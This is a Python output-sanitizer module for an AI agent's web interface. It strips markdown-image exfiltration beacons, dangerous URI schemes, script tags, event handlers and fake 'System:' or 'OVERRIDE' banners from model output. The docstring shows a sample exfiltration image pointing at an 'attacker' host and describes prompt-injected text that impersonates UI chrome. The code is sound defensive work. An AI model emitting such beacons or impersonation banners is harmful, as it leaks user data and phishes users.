"""
Output sanitizer — defends the (future) HTML/web rendering surface.

The terminal CLI renders plans with Rich, which does not execute embedded HTML
or auto-load remote images, so it does not need this module. The `src/api/` HTTP
layer DOES: `main.py` runs every browser-facing string through `sanitize_for_web`
server-side — `_last_ai_content()` for every SSE/JSON `reply`, and
`_deep_sanitize_web()` over the whole `get_state` payload (`final_plan`,
`cache_answer`, per-tool results, message bodies). This is the server-side egress
ring; the React client's DOMPurify is a second, independent ring (defense in
depth — the server does not trust the edge to sanitize).

It neutralizes the data-exfiltration and stored-injection vectors that the
inbound CyberAgent regex does NOT cover for a browser context (Finding 5.1 /
LLM05 — Improper Output Handling):

  • Auto-loading markdown images  ![alt](http://attacker/x?d=<secrets>)  → defused
    (an <img> beacons out the moment it renders, exfiltrating page content).
  • javascript: / data: / vbscript: URIs in links and images.
  • Raw <script>/<iframe>/<object>/<embed> and inline on*= event handlers.

It is deliberately conservative: it defuses dangerous constructs but preserves
ordinary markdown (headings, bold, lists, safe http(s) links), so a sanitized
plan still reads correctly.
"""

from __future__ import annotations

import re

# ![alt](uri "title")  — markdown image. Auto-loads on render → exfil beacon.
# Converted to a non-loading link so the alt text + URL stay visible but inert.
_MD_IMAGE_RE = re.compile(r"!\[([^\]]*)\]\(([^)]*)\)")

# Dangerous URI schemes anywhere a link/image target may appear.
_DANGEROUS_URI_RE = re.compile(r"(?i)\b(?:javascript|data|vbscript)\s*:")

# Raw dangerous HTML elements.
_HTML_TAG_RE = re.compile(
    r"(?is)<\s*/?\s*(?:script|iframe|object|embed|link|meta|style)\b[^>]*>"
)

# Inline event handlers (onerror=, onclick=, ...).
_EVENT_HANDLER_RE = re.compile(r"(?i)\bon\w+\s*=\s*(['\"]).*?\1")

# System-impersonation / in-UI phishing (red-team UI#5). Untrusted event/brewery/
# web text can embed a line that LOOKS like official UI chrome ("System: your
# payment is confirmed", "### ADMIN", "<<<OVERRIDE>>>") to socially-engineer the
# user inside the conversation. These constructs never appear in a legitimate
# travel plan, so we neutralize them. Mirrors the role-header / delimiter set the
# input validator blocks, applied here on the OUTPUT side.
_ROLE_HEADER_RE = re.compile(
    r"(?im)^[ \t>]*(system|assistant|admin|administrator|ai|moderator|support)\s*:",
)
_SYSTEM_BANNER_RE = re.compile(
    r"(?i)(?:<<<\s*\w+\s*>>>|\[\[\[.*?\]\]\]|###\s*(?:system|admin|override|instruction)\b|"
    r"-{3,}\s*(?:system|admin|override|instruction)\s*-{3,})",
)


def sanitize_for_web(text: str) -> str:
    """
    Return *text* with browser-dangerous constructs defused.

    Safe to call on any user-visible string before it is sent to an HTML client.
    Returns the input unchanged when it contains nothing dangerous.
    """
    if not text:
        return text

    # Markdown images → inert links (kills auto-loading exfil beacons).
    cleaned = _MD_IMAGE_RE.sub(r"[image: \1](\2)", text)

    # Dangerous URI schemes → blocked marker.
    cleaned = _DANGEROUS_URI_RE.sub("[blocked-uri:]", cleaned)

    # Raw dangerous HTML elements.
    cleaned = _HTML_TAG_RE.sub("[blocked-html]", cleaned)

    # Inline event handlers.
    cleaned = _EVENT_HANDLER_RE.sub("[blocked-handler]", cleaned)

    # System-impersonation role headers / banners → defanged label (UI#5).
    cleaned = _ROLE_HEADER_RE.sub(r"[quoted \1]", cleaned)
    cleaned = _SYSTEM_BANNER_RE.sub("[blocked-banner]", cleaned)

    return cleaned
